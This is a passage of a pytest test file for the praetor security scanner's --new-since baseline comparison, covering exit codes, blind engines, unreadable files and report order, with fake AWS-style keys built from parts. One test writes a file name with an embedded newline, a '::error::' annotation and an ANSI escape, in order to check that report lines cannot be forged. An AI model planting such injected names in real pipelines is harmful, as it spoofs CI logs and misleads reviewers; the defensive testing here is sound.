"""
--new-since marks findings against one or more base folders and, with
--fail-on, fails only on a new finding. A hole in the compare exits 3.

Each test names the guard it protects. Secrets are built from parts so this
file is not itself a finding.
"""
import json
import os
import re
import subprocess
import sys
import types

import pytest

import core
import engine_aisec
import engine_sast
import engine_secrets
import praetor

_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
_PRAETOR = os.path.join(_ROOT, "scripts", "praetor.py")
_KEY_A = "AKIA" + "Q7RTZWMK" + "9L2VD4NB"
_KEY_B = "AKIA" + "M4N8P2Q6" + "R1T5V9W3"
_BAD = b"# a comment\nvalue = 1\n" + b"\xff" + b"\nmore = 2\n"
_PAD = "x" * 200
_HASH64 = re.compile(r"[0-9a-fA-F]{64}")
_SKIP_DIRS = (
    "build", "vendor", "env", "out", "target", "coverage",
    "node_modules", "dist", ".hg", ".svn",
)
RULE = "praetor-py-eval-exec"
DUMP = ('config = Valid { rules =\n  [{ Rule.id = ("r", _);\n'
        "  target_selector = (Some [%s]);\n"
        "  target_analyzer = x; paths = None; }];\n  invalid_rules = [];\n}\n")
EXTENSIONS = ("Language to supported file extension mappings:\n"
              "python->.py\njs->.js\nts->.ts\nbash->.sh\nruby->.rb\nhtml->.html\n")


def _write(root, name, data):
    path = os.path.join(root, name)
    parent = os.path.dirname(path)
    if parent:
        os.makedirs(parent, exist_ok=True)
    if isinstance(data, bytes):
        with open(path, "wb") as fh:
            fh.write(data)
    else:
        with open(path, "w", encoding="utf-8", newline="") as fh:
            fh.write(data)
    return path


def _pair(tmp_path):
    base = tmp_path / "base"
    head = tmp_path / "head"
    base.mkdir()
    head.mkdir()
    _write(base, "ok.py", "x = 1\n")
    _write(head, "ok.py", "x = 1\n")
    return str(base), str(head)


def _run(target, *extra, engines="secrets,aisec"):
    return subprocess.run(
        [sys.executable, _PRAETOR, str(target), "--engines", engines,
         "--no-registry", "--quiet", *extra],
        capture_output=True, text=True, encoding="utf-8", errors="replace",
    )


def _json(proc):
    return json.loads(proc.stdout)


def _no_hash(proc):
    blob = (proc.stdout or "") + (proc.stderr or "")
    assert not _HASH64.search(blob), blob


# -- wrong use ----------------------------------------------------------------

def test_exclude_with_new_since_is_wrong_use(tmp_path):
    """Guard: --exclude with --new-since exits 2 before any scan."""
    base, head = _pair(tmp_path)
    proc = _run(head, "--new-since", base, "--exclude", "ok")
    assert proc.returncode == 2
    assert proc.stderr.strip()
    assert "FINDINGS" not in proc.stdout


def test_allow_degraded_with_new_since_is_wrong_use(tmp_path):
    """Guard: --allow-degraded with --new-since exits 2 before any scan."""
    base, head = _pair(tmp_path)
    proc = _run(head, "--new-since", base, "--allow-degraded")
    assert proc.returncode == 2
    assert proc.stderr.strip()
    assert "FINDINGS" not in proc.stdout


def test_honor_inline_ignores_with_new_since_is_wrong_use(tmp_path):
    """Guard: --honor-inline-ignores with --new-since exits 2 before any scan."""
    base, head = _pair(tmp_path)
    proc = _run(head, "--new-since", base, "--honor-inline-ignores")
    assert proc.returncode == 2
    assert proc.stderr.strip()
    assert "FINDINGS" not in proc.stdout


def test_missing_target_folder_is_wrong_use(tmp_path):
    """Guard: a target that is not an existing folder exits 2."""
    base, _head = _pair(tmp_path)
    proc = _run(str(tmp_path / "gone"), "--new-since", base)
    assert proc.returncode == 2
    assert proc.stderr.strip()


def test_target_file_is_wrong_use(tmp_path):
    """Guard: a target that is a file, not a folder, exits 2."""
    base, head = _pair(tmp_path)
    proc = _run(os.path.join(head, "ok.py"), "--new-since", base)
    assert proc.returncode == 2
    assert proc.stderr.strip()


def test_missing_base_folder_is_wrong_use(tmp_path):
    """Guard: a base that is not an existing folder exits 2."""
    _base, head = _pair(tmp_path)
    proc = _run(head, "--new-since", str(tmp_path / "gone"))
    assert proc.returncode == 2
    assert proc.stderr.strip()


def test_target_link_is_wrong_use(tmp_path):
    """Guard: a target that is a link exits 2."""
    base, head = _pair(tmp_path)
    link = tmp_path / "head-link"
    link.symlink_to(head)
    proc = _run(str(link), "--new-since", base)
    assert proc.returncode == 2
    assert proc.stderr.strip()


def test_base_link_is_wrong_use(tmp_path):
    """Guard: a base that is a link exits 2."""
    base, head = _pair(tmp_path)
    link = tmp_path / "base-link"
    link.symlink_to(base)
    proc = _run(head, "--new-since", str(link))
    assert proc.returncode == 2
    assert proc.stderr.strip()


def test_empty_base_string_is_wrong_use(tmp_path):
    """Guard: an empty --new-since value exits 2."""
    _base, head = _pair(tmp_path)
    proc = _run(head, "--new-since", "")
    assert proc.returncode == 2
    assert proc.stderr.strip()


def test_same_folder_is_wrong_use(tmp_path):
    """Guard: a base that is the target folder exits 2."""
    _base, head = _pair(tmp_path)
    proc = _run(head, "--new-since", head)
    assert proc.returncode == 2
    assert proc.stderr.strip()


def test_base_inside_target_is_wrong_use(tmp_path):
    """Guard: a base that lies inside the target exits 2."""
    _base, head = _pair(tmp_path)
    inner = os.path.join(head, "nested")
    os.makedirs(inner)
    _write(inner, "ok.py", "x = 1\n")
    proc = _run(head, "--new-since", inner)
    assert proc.returncode == 2
    assert proc.stderr.strip()


def test_target_inside_base_is_wrong_use(tmp_path):
    """Guard: a target that lies inside a base exits 2."""
    base, _head = _pair(tmp_path)
    inner = os.path.join(base, "nested")
    os.makedirs(inner)
    _write(inner, "ok.py", "x = 1\n")
    proc = _run(inner, "--new-since", base)
    assert proc.returncode == 2
    assert proc.stderr.strip()


# -- exit table ---------------------------------------------------------------

def test_exit_2_is_wrong_use(tmp_path):
    """Guard: wrong use of --new-since is exit 2."""
    _base, head = _pair(tmp_path)
    proc = _run(head, "--new-since", "", "--fail-on", "HIGH")
    assert proc.returncode == 2


def test_exit_3_when_nothing_was_examined(tmp_path):
    """Guard: a target that opened no files exits 3, as today."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    base.mkdir()
    head.mkdir()
    proc = _run(str(head), "--new-since", str(base), "--fail-on", "HIGH")
    assert proc.returncode == 3
    assert "NOTHING WAS EXAMINED" in proc.stderr


def test_exit_1_for_a_new_finding(tmp_path):
    """Guard: a new finding at or above LEVEL from a measured engine exits 1."""
    base, head = _pair(tmp_path)
    _write(head, "keys.py", 'KEY = "' + _KEY_A + '"\n')
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH")
    assert proc.returncode == 1
    _no_hash(proc)


def test_exit_0_when_every_finding_is_known(tmp_path):
    """Guard: known findings alone exit 0."""
    base, head = _pair(tmp_path)
    _write(base, "keys.py", 'KEY = "' + _KEY_A + '"\n')
    _write(head, "keys.py", 'KEY = "' + _KEY_A + '"\n')
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH")
    assert proc.returncode == 0
    _no_hash(proc)


# -- reasons a to f -----------------------------------------------------------

def test_reason_a_new_unreadable_file(tmp_path):
    """Guard: a new unread file blinds the engine and exits 3."""
    base, head = _pair(tmp_path)
    _write(head, "bad.py", _BAD)
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH")
    assert proc.returncode == 3
    assert "bad.py" in proc.stderr
    _no_hash(proc)


def test_reason_a_semgrep_timeout_names_the_budget(tmp_path, monkeypatch, capsys):
    """Guard: a semgrep timeout names PRAETOR_SEMGREP_TIMEOUT."""
    base, head = _pair(tmp_path)
    _write(head, "app.py", "y()\n")
    _write(base, "app.py", "y()\n")

    monkeypatch.setattr(core.ToolFinder, "find", lambda self, name: (
        "/trusted/semgrep" if name == "semgrep" else None))

    def run_tool(cmd, *, timeout, tools=None, env=None):
        if "--json" in cmd:
            data = {"results": [], "errors": [{"level": "warn", "type": "Timeout"}],
                    "paths": {"scanned": []}}
            return subprocess.CompletedProcess(cmd, 0, json.dumps(data), "")
        if "--dump-engine-path" in cmd:
            out = "/trusted/semgrep-core\n"
        elif "-dump_extensions" in cmd:
            out = EXTENSIONS
        elif "dump-config" in cmd:
            out = DUMP % "Python; Js; Ts"
        else:
            out = "1.177.0\n"
        return subprocess.CompletedProcess(cmd, 0, out, "")

    monkeypatch.setattr(core, "run_tool", run_tool)
    rc = praetor.main([
        head, "--new-since", base, "--engines", "sast", "--no-registry",
        "--fail-on", "HIGH", "--quiet",
    ])
    err = capsys.readouterr().err
    assert rc == 3
    assert "PRAETOR_SEMGREP_TIMEOUT" in err


def test_reason_b_new_oversize_file(tmp_path, monkeypatch, capsys):
    """Guard: a new skipped oversize file exits 3 and names --max-file-size."""
    base, head = _pair(tmp_path)
    _write(head, "big.py", _PAD)
    rc = praetor.main([
        head, "--new-since", base, "--engines", "secrets,aisec", "--no-registry",
        "--fail-on", "HIGH", "--quiet", "--max-file-size", "80",
    ])
    err = capsys.readouterr().err
    assert rc == 3
    assert "--max-file-size" in err
    assert "big.py" in err


def test_reason_c_new_finding_from_engine_blind_in_base(tmp_path, monkeypatch, capsys):
    """Guard: a new finding of an engine that was blind in the base exits 3."""
    base, head = _pair(tmp_path)
    _write(head, "keys.py", 'KEY = "' + _KEY_A + '"\n')
    seen = {"n": 0}
    real = engine_secrets.scan

    def scan(files, read_text):
        seen["n"] += 1
        if seen["n"] == 1:
            raise RuntimeError("stopped")
        return real(files, read_text)

    monkeypatch.setattr(engine_secrets, "scan", scan)
    rc = praetor.main([
        head, "--new-since", base, "--engines", "secrets,aisec", "--no-registry",
        "--fail-on", "HIGH", "--quiet",
    ])
    err = capsys.readouterr().err
    assert rc == 3
    assert "cannot tell if they are new" in err.lower() or "CANNOT TELL IF THEY ARE NEW" in err


def test_reason_d_scope_floor(tmp_path, monkeypatch, capsys):
    """Guard: code only in a skipped folder still exits 3."""
    base, head = _pair(tmp_path)
    real = praetor._scan_tree

    def wrapped(target, args, engines, identities=False, **kwargs):
        scan = real(target, args, engines, identities=identities, **kwargs)
        if os.path.abspath(target) == os.path.abspath(head):
            scan.scope_stats["skipped_code_files"] = 3
            scan.scope_stats["kept_code_files"] = 0
        return scan

    monkeypatch.setattr(praetor, "_scan_tree", wrapped)
    rc = praetor.main([
        head, "--new-since", base, "--engines", "secrets,aisec", "--no-registry",
        "--fail-on", "HIGH", "--quiet",
    ])
    err = capsys.readouterr().err
    assert rc == 3
    assert "NO CODE WAS EXAMINED" in err


def test_reason_e_new_unreadable_is_named(tmp_path):
    """Guard: a new unreadable file is named on stderr."""
    base, head = _pair(tmp_path)
    _write(head, "fresh.py", _BAD)
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH")
    assert proc.returncode == 3
    assert "fresh.py" in proc.stderr


def test_reason_f_nothing_measured(tmp_path, monkeypatch, capsys):
    """Guard: no engine measured and none is excused exits 3."""
    base, head = _pair(tmp_path)
    real = praetor._scan_tree

    def wrapped(target, args, engines, identities=False, **kwargs):
        scan = real(target, args, engines, identities=identities, **kwargs)
        for name in list(scan.engine_meta):
            scan.engine_meta[name] = {
                "status": "not-applicable", "detail": "held out"}
        scan.meta["engines"] = scan.engine_meta
        scan.gaps.clear()
        return scan

    monkeypatch.setattr(praetor, "_scan_tree", wrapped)
    rc = praetor.main([
        head, "--new-since", base, "--engines", "secrets,aisec", "--no-registry",
        "--fail-on", "HIGH", "--quiet",
    ])
    err = capsys.readouterr().err
    assert rc == 3
    assert "NOTHING WAS MEASURED" in err


# -- skipped folders ----------------------------------------------------------

@pytest.mark.parametrize("folder", _SKIP_DIRS)
def test_new_finding_in_a_default_skip_folder_exits_1(tmp_path, folder):
    """Guard: a new finding in a folder the default list skips still exits 1."""
    base, head = _pair(tmp_path)
    _write(head, folder + "/keys.py", 'KEY = "' + _KEY_A + '"\n')
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH")
    assert proc.returncode == 1, proc.stderr
    assert folder + "/keys.py" in proc.stdout


@pytest.mark.parametrize("folder", _SKIP_DIRS)
def test_new_key_in_a_default_skip_folder_exits_1(tmp_path, folder):
    """Guard: a new key in a folder the default list skips still exits 1."""
    base, head = _pair(tmp_path)
    _write(head, folder + "/id.py", 'TOKEN = "' + _KEY_B + '"\n')
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH")
    assert proc.returncode == 1, proc.stderr


def test_key_inside_git_has_no_effect(tmp_path):
    """Guard: a key under .git/ that is not a hook does not change the exit."""
    base, head = _pair(tmp_path)
    _write(head, ".git/config", 'KEY = "' + _KEY_A + '"\n')
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH")
    assert proc.returncode == 0, proc.stdout + proc.stderr


def test_sast_new_since_excludes_only_git(tmp_path, monkeypatch):
    """Guard: with --new-since the semgrep command excludes only .git."""
    base, head = _pair(tmp_path)
    _write(head, "app.py", "y()\n")
    _write(base, "app.py", "y()\n")
    started = []
    monkeypatch.setattr(core.ToolFinder, "find", lambda self, name: (
        "/trusted/semgrep" if name == "semgrep" else None))

    def run_tool(cmd, *, timeout, tools=None, env=None):
        started.append(list(cmd))
        if "--json" in cmd:
            folder = cmd[-1]
            opened = []
            if os.path.isdir(folder):
                for at, _dirs, names in os.walk(folder):
                    for name in names:
                        if name.endswith(".py"):
                            opened.append(os.path.join(at, name))
            data = {"results": [], "errors": [], "paths": {"scanned": opened}}
            return subprocess.CompletedProcess(cmd, 0, json.dumps(data), "")
        if "--dump-engine-path" in cmd:
            out = "/trusted/semgrep-core\n"
        elif "-dump_extensions" in cmd:
            out = EXTENSIONS
        elif "dump-config" in cmd:
            out = DUMP % "Python; Js; Ts"
        else:
            out = "1.177.0\n"
        return subprocess.CompletedProcess(cmd, 0, out, "")

    monkeypatch.setattr(core, "run_tool", run_tool)
    rc = praetor.main([
        head, "--new-since", base, "--engines", "sast", "--no-registry",
        "--fail-on", "HIGH", "--quiet",
    ])
    assert rc == 0
    scans = [cmd for cmd in started if "--json" in cmd]
    assert scans
    for cmd in scans:
        excluded = [cmd[i + 1] for i, word in enumerate(cmd) if word == "--exclude"]
        assert excluded == [".git"]


# -- unreadable files ---------------------------------------------------------

def test_twenty_one_old_unreadable_files_exit_0(tmp_path):
    """Guard: 21 unread files that are all old exit 0."""
    base, head = _pair(tmp_path)
    for i in range(21):
        name = "bad%02d.py" % i
        _write(base, name, _BAD)
        _write(head, name, _BAD)
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH")
    assert proc.returncode == 0, proc.stderr
    _no_hash(proc)


def test_one_new_unreadable_among_old_exits_3(tmp_path):
    """Guard: one new unread file among old ones exits 3 and names it."""
    base, head = _pair(tmp_path)
    for i in range(21):
        name = "bad%02d.py" % i
        _write(base, name, _BAD)
        _write(head, name, _BAD)
    _write(head, "fresh.py", _BAD)
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH")
    assert proc.returncode == 3
    assert "fresh.py" in proc.stderr


def _walk_in_order(reverse):
    """Walk with folders and files sorted. Keep the os.walk arguments and dirs pruning."""
    real = os.walk

    def ordered(top, topdown=True, onerror=None, followlinks=False):
        for root, dirs, files in real(
                top, topdown=topdown, onerror=onerror, followlinks=followlinks):
            dirs.sort(reverse=reverse)
            files.sort(reverse=reverse)
            yield root, dirs, files

    return ordered


@pytest.mark.parametrize("order", ("up", "down"))
def test_one_old_and_one_new_unreadable_names_only_the_new(
        tmp_path, capsys, monkeypatch, order):
    """Guard: one old and one new unread file exits 3 and stderr names only the new one."""
    monkeypatch.setattr(os, "walk", _walk_in_order(order == "down"))
    base, head = _pair(tmp_path)
    _write(base, "oldbad.py", _BAD)
    _write(head, "oldbad.py", _BAD)
    _write(head, "newbad.py", _BAD)
    rc = praetor.main([
        head, "--new-since", base, "--engines", "secrets,aisec", "--no-registry",
        "--fail-on", "HIGH", "--quiet",
    ])
    err = capsys.readouterr().err
    assert rc == 3
    assert "UnicodeDecodeError newbad.py" in err
    other = "\n".join(
        line for line in err.splitlines() if "NOT READ IN FULL" not in line)
    assert "oldbad.py" not in other
    assert "NOT READ IN FULL" in err
    assert "oldbad.py" in err


def test_only_a_new_unreadable_keeps_the_detail_text(tmp_path, capsys):
    """Guard: an engine with only a new unread file still prints the detail text."""
    base, head = _pair(tmp_path)
    _write(head, "newbad.py", _BAD)
    rc = praetor.main([
        head, "--new-since", base, "--engines", "secrets,aisec", "--no-registry",
        "--fail-on", "HIGH", "--quiet",
    ])
    err = capsys.readouterr().err
    assert rc == 3
    assert "could not be decoded" in err
    assert "first:" in err
    assert "newbad.py" in err


def test_old_and_new_unreadable_count_is_the_new_files_only(tmp_path, capsys):
    """Guard: with two old unread files and one new, the ENGINE BLIND count is 1."""
    base, head = _pair(tmp_path)
    _write(base, "olda.py", _BAD)
    _write(base, "oldb.py", _BAD)
    _write(head, "olda.py", _BAD)
    _write(head, "oldb.py", _BAD)
    _write(head, "newbad.py", _BAD)
    rc = praetor.main([
        head, "--new-since", base, "--engines", "secrets,aisec", "--no-registry",
        "--fail-on", "HIGH", "--quiet",
    ])
    err = capsys.readouterr().err
    assert rc == 3
    blind = [line for line in err.splitlines() if "ENGINE BLIND" in line]
    assert blind
    assert all("1 new or changed file(s) were not read by this engine" in line
               for line in blind)
    other = "\n".join(
        line for line in err.splitlines() if "NOT READ IN FULL" not in line)
    assert "olda.py" not in other
    assert "oldb.py" not in other
    assert "newbad.py" in err
    assert "NOT READ IN FULL" in err
    assert "olda.py" in err
    assert "oldb.py" in err


def test_new_finding_and_new_unreadable_exit_1_and_name_both(tmp_path):
    """Guard: a new finding with a new unread file exits 1 and stderr names both."""
    base, head = _pair(tmp_path)
    _write(head, "keys.py", 'KEY = "' + _KEY_A + '"\n')
    _write(head, "bad.py", _BAD)
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH")
    assert proc.returncode == 1
    assert "keys.py" in proc.stderr
    assert "bad.py" in proc.stderr


def test_min_severity_does_not_hide_a_new_high_from_the_gate(tmp_path):
    """Guard: --min-severity CRITICAL still exits 1 on a new HIGH, and says one is hidden."""
    base, head = _pair(tmp_path)
    _write(head, "keys.py", 'KEY = "' + _KEY_A + '"\n')
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH",
                "--min-severity", "CRITICAL")
    assert proc.returncode == 1
    assert "1 finding" in proc.stdout
    assert "hidden" in proc.stdout


def test_blind_base_without_a_new_finding_exits_0(tmp_path):
    """Guard: a blind engine in the base does not fail a target with no new finding of it."""
    base, head = _pair(tmp_path)
    _write(base, "bad.py", _BAD)
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH")
    assert proc.returncode == 0, proc.stderr


def test_known_in_one_of_two_bases_is_enough(tmp_path):
    """Guard: a finding known to one of two bases is not new."""
    base_a = tmp_path / "a"
    base_b = tmp_path / "b"
    head = tmp_path / "head"
    for folder in (base_a, base_b, head):
        folder.mkdir()
        _write(folder, "ok.py", "x = 1\n")
    _write(base_a, "keys.py", 'KEY = "' + _KEY_A + '"\n')
    _write(head, "keys.py", 'KEY = "' + _KEY_A + '"\n')
    proc = _run(str(head), "--new-since", str(base_a), "--new-since", str(base_b),
                "--fail-on", "HIGH")
    assert proc.returncode == 0, proc.stderr


def test_finding_no_base_has_exits_1(tmp_path):
    """Guard: a finding that no base holds exits 1."""
    base_a = tmp_path / "a"
    base_b = tmp_path / "b"
    head = tmp_path / "head"
    for folder in (base_a, base_b, head):
        folder.mkdir()
        _write(folder, "ok.py", "x = 1\n")
    _write(head, "keys.py", 'KEY = "' + _KEY_A + '"\n')
    proc = _run(str(head), "--new-since", str(base_a), "--new-since", str(base_b),
                "--fail-on", "HIGH")
    assert proc.returncode == 1


def test_without_fail_on_new_findings_exit_0_and_are_marked(tmp_path):
    """Guard: without --fail-on a new finding is marked and the exit stays 0."""
    base, head = _pair(tmp_path)
    _write(head, "keys.py", 'KEY = "' + _KEY_A + '"\n')
    proc = _run(head, "--new-since", base, "--format", "json")
    assert proc.returncode == 0, proc.stderr
    doc = _json(proc)
    states = {f["baseline_state"] for f in doc["findings"]}
    assert "new" in states
    _no_hash(proc)


def test_without_new_since_json_keeps_the_fixed_form(tmp_path):
    """Guard: without --new-since every baseline_state is empty and compare is null."""
    _base, head = _pair(tmp_path)
    _write(head, "keys.py", 'KEY = "' + _KEY_A + '"\n')
    proc = _run(head, "--format", "json")
    doc = _json(proc)
    assert doc["meta"]["compare"] is None
    assert doc["findings"]
    assert all(f["baseline_state"] == "" for f in doc["findings"])
    assert all(f["baseline_state"] == "" for f in doc["filtered"])
    _no_hash(proc)


def test_text_blocks_keep_their_order(tmp_path):
    """Guard: the FINDINGS blocks appear in the stated order."""
    base, head = _pair(tmp_path)
    _write(base, "old.py", 'KEY = "' + _KEY_A + '"\n')
    _write(head, "old.py", 'KEY = "' + _KEY_A + '"\n# pad\n')
    _write(head, "new.py", 'KEY = "' + _KEY_B + '"\n')
    proc = _run(head, "--new-since", base)
    text = proc.stdout
    marks = [
        "NEW (",
        "KNOWN, BUT THIS FILE CHANGED (",
        "NOT SCANNED",
        "KNOWN (",
        "GONE:",
        "Exit 0 with --new-since means: no new finding.",
    ]
    at = 0
    for mark in marks:
        found = text.find(mark, at)
        assert found >= 0, mark
        at = found + len(mark)
    assert "Known findings:" in text
    _no_hash(proc)


@pytest.mark.skipif(os.name == "nt", reason="the file system refuses these names")
def test_hostile_name_cannot_forge_a_line_in_not_scanned(tmp_path):
    """Guard: a line break and an escape in a skipped name cannot forge a report line."""
    base, head = _pair(tmp_path)
    name = "n\n::error::x\x1b[31m.py"
    with open(os.path.join(os.fsencode(head), os.fsencode(name)), "wb") as fh:
        fh.write(_BAD)
    proc = _run(head, "--new-since", base)
    text = proc.stdout
    assert "NOT SCANNED" in text
    assert "\x1b" not in text
    assert not any(line.lstrip().startswith("::") for line in text.splitlines())
    _no_hash(proc)


def test_changed_line_says_a_comment_or_marker_still_counts_as_new(tmp_path):
    """Guard: a finding that is new because its line changed names that rule."""
    base, head = _pair(tmp_path)
    _write(base, "keys.py", 'KEY = "' + _KEY_A + '"\n')
    _write(head, "keys.py", 'KEY = "' + _KEY_A + '"  # praetor:ignore\n')
    proc = _run(head, "--new-since", base)
    assert proc.returncode == 0, proc.stderr
    assert "NEW (1)" in proc.stdout
    assert (
        "A changed line counts as new, also when only a comment or a marker was added."
        in proc.stdout
    )
    _no_hash(proc)


def test_equal_findings_line(tmp_path):
    """Guard: a third equal finding prints that 1 of 3 equal findings is new."""
    base, head = _pair(tmp_path)
    line = 'KEY = "' + _KEY_A + '"\n'
    _write(base, "keys.py", line + line)
    _write(head, "keys.py", line + line + line)
    proc = _run(head, "--new-since", base)
    assert "1 of 3 equal" in proc.stdout
    _no_hash(proc)


def test_report_holds_no_64_hex_digest(tmp_path):
    """Guard: JSON, text and stderr never hold a 64-character hex digest."""
    base, head = _pair(tmp_path)
    _write(head, "keys.py", 'KEY = "' + _KEY_A + '"\n')
    text = _run(head, "--new-since", base, "--fail-on", "HIGH")
    js = _run(head, "--new-since", base, "--fail-on", "HIGH", "--format", "json")
    _no_hash(text)
    _no_hash(js)


def _keys(node):
    if isinstance(node, dict):
        for key, value in node.items():
            yield key
            yield from _keys(value)
    elif isinstance(node, list):
        for item in node:
            yield from _keys(item)


def _sast_tool(monkeypatch, errors_for):
    monkeypatch.setattr(core.ToolFinder, "find", lambda self, name: (
        "/trusted/semgrep" if name == "semgrep" else None))

    def run_tool(cmd, *, timeout, tools=None, env=None):
        if "--json" in cmd:
            folder = cmd[-1]
            opened = []
            if os.path.isdir(folder):
                for at, _dirs, names in os.walk(folder):
                    for name in names:
                        if name.endswith(".py"):
                            opened.append(os.path.join(at, name))
            data = {"results": [], "errors": errors_for(folder, opened),
                    "paths": {"scanned": opened}}
            return subprocess.CompletedProcess(cmd, 0, json.dumps(data), "")
        if "--dump-engine-path" in cmd:
            out = "/trusted/semgrep-core\n"
        elif "-dump_extensions" in cmd:
            out = EXTENSIONS
        elif "dump-config" in cmd:
            out = DUMP % "Python; Js; Ts"
        else:
            out = "1.177.0\n"
        return subprocess.CompletedProcess(cmd, 0, out, "")

    monkeypatch.setattr(core, "run_tool", run_tool)


# -- missing guards -----------------------------------------------------------

def test_new_since_sets_default_skips_disabled(tmp_path):
    """Guard: --new-since sets meta.scope.default_skips_disabled."""
    base, head = _pair(tmp_path)
    proc = _run(head, "--new-since", base, "--format", "json")
    assert proc.returncode == 0, proc.stderr
    assert _json(proc)["meta"]["scope"]["default_skips_disabled"] is True


def test_target_link_with_trailing_slash_is_wrong_use(tmp_path):
    """Guard: a target link whose text ends with / exits 2."""
    base, head = _pair(tmp_path)
    link = tmp_path / "head-link"
    link.symlink_to(head)
    proc = _run(str(link) + "/", "--new-since", base)
    assert proc.returncode == 2
    assert proc.stderr.strip()


def test_base_link_with_trailing_slash_is_wrong_use(tmp_path):
    """Guard: a base link whose text ends with / exits 2."""
    base, head = _pair(tmp_path)
    link = tmp_path / "base-link"
    link.symlink_to(base)
    proc = _run(head, "--new-since", str(link) + "/")
    assert proc.returncode == 2
    assert proc.stderr.strip()


def test_base_inside_target_after_resolving_a_parent_link_is_wrong_use(tmp_path):
    """Guard: a base inside the target only after a parent link is resolved exits 2."""
    _base, head = _pair(tmp_path)
    inner = os.path.join(head, "nested")
    os.makedirs(inner)
    _write(inner, "ok.py", "x = 1\n")
    alias = tmp_path / "alias"
    alias.symlink_to(head)
    proc = _run(head, "--new-since", str(alias / "nested"))
    assert proc.returncode == 2
    assert proc.stderr.strip()


def test_changed_unread_byte_exits_3_when_engine_is_not_blind(
        tmp_path, monkeypatch, capsys):
    """Guard: one changed unread byte exits 3 by reason e when the engine is not blind."""
    base, head = _pair(tmp_path)
    _write(base, "bad.py", _BAD)
    changed = bytearray(_BAD)
    changed[-2] ^= 1
    _write(head, "bad.py", bytes(changed))
    real = praetor._scan_tree

    def wrapped(target, args, engines, identities=False, **kwargs):
        scan = real(target, args, engines, identities=identities, **kwargs)
        for name in list(scan.engine_meta):
            scan.engine_meta[name] = {"status": "ok", "detail": "held"}
        scan.meta["engines"] = scan.engine_meta
        scan.gaps.clear()
        return scan

    monkeypatch.setattr(praetor, "_scan_tree", wrapped)
    rc = praetor.main([
        head, "--new-since", base, "--engines", "secrets,aisec", "--no-registry",
        "--fail-on", "HIGH", "--quiet",
    ])
    err = capsys.readouterr().err
    assert rc == 3
    assert "NEW UNREADABLE FILE" in err
    assert "bad.py" in err


def test_same_unread_bytes_at_a_path_the_base_could_read_exit_3(
        tmp_path, monkeypatch, capsys):
    """Guard: unread bytes the base could read still exit 3, even when unchanged."""
    base, head = _pair(tmp_path)
    real = praetor._scan_tree

    def wrapped(target, args, engines, identities=False, **kwargs):
        scan = real(target, args, engines, identities=identities, **kwargs)
        if os.path.abspath(target) == os.path.abspath(head):
            path = os.path.join(head, "ok.py")
            scan.unreadable.append((path, "held"))
            for name in list(scan.engine_meta):
                scan.engine_meta[name] = {"status": "ok", "detail": "held"}
            scan.meta["engines"] = scan.engine_meta
            scan.gaps.clear()
        return scan

    monkeypatch.setattr(praetor, "_scan_tree", wrapped)
    rc = praetor.main([
        head, "--new-since", base, "--engines", "secrets,aisec", "--no-registry",
        "--fail-on", "HIGH", "--quiet",
    ])
    err = capsys.readouterr().err
    assert rc == 3
    assert "NEW UNREADABLE FILE" in err
    assert "ok.py" in err


def test_named_file_blind_in_the_base_does_not_block_a_new_finding(tmp_path):
    """Guard: a base blind only on named files still lets a new finding exit 1."""
    base, head = _pair(tmp_path)
    _write(base, "bad.py", _BAD)
    _write(head, "keys.py", 'KEY = "' + _KEY_A + '"\n')
    proc = _run(head, "--new-since", base, "--fail-on", "HIGH")
    assert proc.returncode == 1, proc.stderr
    _no_hash(proc)


def test_second_base_blind_without_a_file_exits_3(tmp_path, monkeypatch, capsys):
    """Guard: a new finding exits 3 when the second base is blind with no file named."""
    base_a = tmp_path / "a"
    base_b = tmp_path / "b"
    head = tmp_path / "head"
    for folder in (base_a, base_b, head):
        folder.mkdir()
        _write(folder, "ok.py", "x = 1\n")
    _write(head, "keys.py", 'KEY = "' + _KEY_A + '"\n')
    seen = {"n": 0}
    real = engine_secrets.scan

    def scan(files, read_text):
        seen["n"] += 1
        if seen["n"] == 2:
            raise RuntimeError("stopped")
        return real(files, read_text)

    monkeypatch.setattr(engine_secrets, "scan", scan)
    rc = praetor.main([
        str(head), "--new-since", str(base_a), "--new-since", str(base_b),
        "--engines", "secrets,aisec", "--no-registry", "--fail-on", "HIGH",
        "--quiet",
    ])
    err = capsys.readouterr().err
    assert rc == 3
    assert "CANNOT TELL IF THEY ARE NEW" in err


def test_known_file_changed_in_one_of_two_bases(tmp_path):
    """Guard: a known finding is known-file-changed when one of two bases differs."""
    base_a = tmp_path / "a"
    base_b = tmp_path / "b"
    head = tmp_path / "head"
    for folder in (base_a, base_b, head):
        folder.mkdir()
        _write(folder, "ok.py", "x = 1\n")
    line = 'KEY = "' + _KEY_A + '"\n'
    _write(base_a, "keys.py", line)
    _write(base_b, "keys.py", line + "# other\n")
    _write(head, "keys.py", line)
    proc = _run(str(head), "--new-since", str(base_a), "--new-since", str(base_b),
                "--format", "json")
    assert proc.returncode == 0, proc.stderr
    states = {f["file"]: f["baseline_state"] for f in _json(proc)["findings"]}
    assert states.get("keys.py") == "known-file-changed"


def test_known_when_the_file_changed_in_no_base(tmp_path):
    """Guard: a known finding stays known when every base holds the same bytes."""
    base, head = _pair(tmp_path)
    line = 'KEY = "' + _KEY_A + '"\n'
    _write(base, "keys.py", line)
    _write(head, "keys.py", line)
    proc = _run(head, "--new-since", base, "--format", "json")
    states = {f["file"]: f["baseline_state"] for f in _json(proc)["findings"]}
    assert states.get("keys.py") == "known"


def test_finding_on_dot_is_known(tmp_path):
    """Guard: a finding whose file is '.' is known."""
    base, head = _pair(tmp_path)
    _write(base, "big.py", _PAD)
    _write(head, "big.py", _PAD)
    proc = _run(head, "--new-since", base, "--format", "json",
                "--max-file-size", "80")
    dots = [f for f in _json(proc)["findings"] if f["file"] == "."]
    assert dots
    assert all(f["baseline_state"] == "known" for f in dots)


def test_changed_medium_block_follows_fail_on(tmp_path):
